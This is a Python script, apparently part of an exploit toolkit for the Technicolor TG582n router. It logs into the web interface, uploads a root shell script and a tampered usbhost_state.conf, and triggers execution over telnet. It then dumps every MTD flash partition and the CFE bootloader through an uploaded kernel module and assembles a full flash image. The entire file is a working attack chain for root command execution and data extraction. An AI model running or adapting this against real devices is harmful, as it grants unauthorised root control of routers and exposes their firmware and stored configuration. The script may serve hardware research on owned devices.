#!/usr/bin/env python3
"""Blind (no shell) MTD partition dumper for the TG582n web+telnet exploit.

Uploads a root command that dd's a /dev/mtdblockN partition to a temporary
file, atomically replaces /tmp/router.bin, and downloads it over HTTP.
"""
import argparse
import hashlib
import os
import re
import sys
import time

from exploit import WebSession, TelnetCli, wait_http, netloc


def trigger(web, target, telnet_port, user, password, command, max_redirects=3):
    rootcmd = ('#!/bin/sh\n' + command + '\n').encode()
    state = (
        'ADMIN_STATE=1\n'
        'OPER_STATE=1\n'
        '/bin/sh /var/tmp/rootcmd >/dev/null 2>&1\n'
    ).encode()
    for attempt in range(3):
        try:
            web.upload('rootcmd', rootcmd)
            web.upload('usbhost_state.conf', state)
            break
        except Exception:
            if attempt == 2:
                raise
            time.sleep(2)
    tel = None
    last = None
    for _ in range(20):
        try:
            tel = TelnetCli(target, telnet_port)
            tel.login(user, password)
            break
        except Exception as e:
            last = e
            if tel is not None:
                try:
                    tel.s.close()
                except Exception:
                    pass
            tel = None
            time.sleep(2)
    if tel is None:
        raise RuntimeError('telnet login failed: %r' % (last,))
    tel.trigger()
    return tel


def get_bin(web, timeout=60, old_etag=None, expected_len=None, text_match=None):
    end = time.time() + timeout
    last_err = None
    while time.time() < end:
        try:
            st, h, b = web.request('/tmp/router.bin', timeout=30)
            if st == 200:
                etag = h.get('ETag')
                changed = (old_etag is None or etag != old_etag)
                if expected_len is not None:
                    if changed and len(b) == expected_len:
                        return b, h
                elif text_match is not None:
                    if changed and text_match in b:
                        return b, h
                else:
                    if changed and b:
                        return b, h
        except Exception as e:
            last_err = e
        time.sleep(1)
    raise RuntimeError('timed out waiting for /tmp/router.bin (last_err=%r)' % (last_err,))


def main():
    ap = argparse.ArgumentParser(description='TG582n blind MTD partition dumper')
    ap.add_argument('--target', required=True)
    ap.add_argument('--http-port', type=int, default=80)
    ap.add_argument('--telnet-port', type=int, default=23)
    ap.add_argument('--user', default='admin')
    ap.add_argument('--password', default='')
    ap.add_argument('--max-redirects', type=int, default=3)
    ap.add_argument('--out', default='flash_dump')
    ap.add_argument('--timeout', type=float, default=120.0)
    ap.add_argument('--full-out', default='tg582n-flash-full.bin',
                    help='assembled 8 MiB image including CFE (default: tg582n-flash-full.bin)')
    ap.add_argument('--cfe-mod', default=os.path.join(os.path.dirname(os.path.abspath(__file__)), 'flashdump.ko'))
    ap.add_argument('--cfe-helper', default=os.path.join(os.path.dirname(os.path.abspath(__file__)), 'cfemod'))
    args = ap.parse_args()

    base = 'http://' + netloc(args.target, args.http_port)
    wait_http(base, timeout=30, max_redirects=args.max_redirects)
    web = WebSession(base, max_redirects=args.max_redirects)
    web.login(args.user, args.password)
    os.makedirs(args.out, exist_ok=True)

    st, h, old = web.request('/tmp/router.bin', timeout=10)
    old_etag = h.get('ETag') if st == 200 else None

    # Read the partition table via a blind root command.
    trigger(web, args.target, args.telnet_port, args.user, args.password,
            'cat /proc/mtd > /var/tmp/mtd.table; /bin/mv /var/tmp/mtd.table /var/tmp/router.bin')
    table, h = get_bin(web, timeout=args.timeout, old_etag=old_etag,
                       text_match=b'mtd0:')
    old_etag = h.get('ETag')
    print('[*] /proc/mtd:\n' + table.decode('latin1', 'replace').strip(), flush=True)

    parts = []
    for line in table.decode('latin1', 'replace').splitlines():
        m = re.match(r'\s*mtd(\d+):\s+([0-9a-fA-F]+)\s+[0-9a-fA-F]+\s+"([^"]*)"', line)
        if m:
            parts.append((int(m.group(1)), int(m.group(2), 16), m.group(3)))

    saved = {}
    for idx, size, name in parts:
        outpath = os.path.join(args.out, 'mtd%d-%s.bin' % (idx, name))
        print('[*] dumping mtd%d (%s, %d bytes) ...' % (idx, name, size), flush=True)
        trigger(web, args.target, args.telnet_port, args.user, args.password,
                'dd if=/dev/mtdblock%d of=/var/tmp/d.bin bs=4096 2>/dev/null; '
                '/bin/mv /var/tmp/d.bin /var/tmp/router.bin' % idx)
        data, h = get_bin(web, timeout=args.timeout, old_etag=old_etag,
                          expected_len=size)
        old_etag = h.get('ETag')
        with open(outpath, 'wb') as f:
            f.write(data)
        saved[name] = data
        print('[*] saved %s (%d bytes)' % (outpath, len(data)), flush=True)

    if args.full_out:
        for path, target_name in ((args.cfe_mod, 'flashdump.ko'), (args.cfe_helper, 'cfemod')):
            if not os.path.isfile(path):
                raise RuntimeError('missing CFE helper: %s' % path)
            web.upload(target_name, open(path, 'rb').read())
        print('[*] downloading CFE (0x0-0x20000) via bcm_flash_read module ...', flush=True)
        trigger(web, args.target, args.telnet_port, args.user, args.password,
                '/bin/chmod 755 /var/tmp/cfemod; '
                '/var/tmp/cfemod > /var/tmp/mod.log 2>&1; '
                'if [ -s /var/tmp/cfe.bin ]; then /bin/mv /var/tmp/cfe.bin /var/tmp/router.bin; '
                'else /bin/cp /var/tmp/mod.log /var/tmp/router.bin; exit 1; fi')
        cfe, h = get_bin(web, timeout=args.timeout, old_etag=old_etag,
                         expected_len=0x20000)
        old_etag = h.get('ETag')
        with open(os.path.join(args.out, 'cfe-0x000000-0x020000.bin'), 'wb') as f:
            f.write(cfe)
        print('[*] saved CFE (%d bytes)' % len(cfe), flush=True)

        img = bytearray(b'\xff' * 0x800000)
        layout = [
            (0x000000, 0x020000, cfe),
            (0x020000, 0x020000, saved['mtdss']),
            (0x040000, 0x070000, saved['userfs']),
            (0x0b0000, 0x0d0000, saved['kernel']),
            (0x180000, 0x680000, saved['rootfs']),
        ]
        for off, size, data in layout:
            if len(data) != size:
                raise RuntimeError('bad partition size at 0x%x: %d != %d' % (off, len(data), size))
            img[off:off + size] = data
        with open(args.full_out, 'wb') as f:
            f.write(img)
        print('[*] wrote %s (%d bytes) sha256=%s' %
              (args.full_out, len(img), hashlib.sha256(img).hexdigest()), flush=True)
    print('[*] done', flush=True)
    return 0


if __name__ == '__main__':
    sys.exit(main())
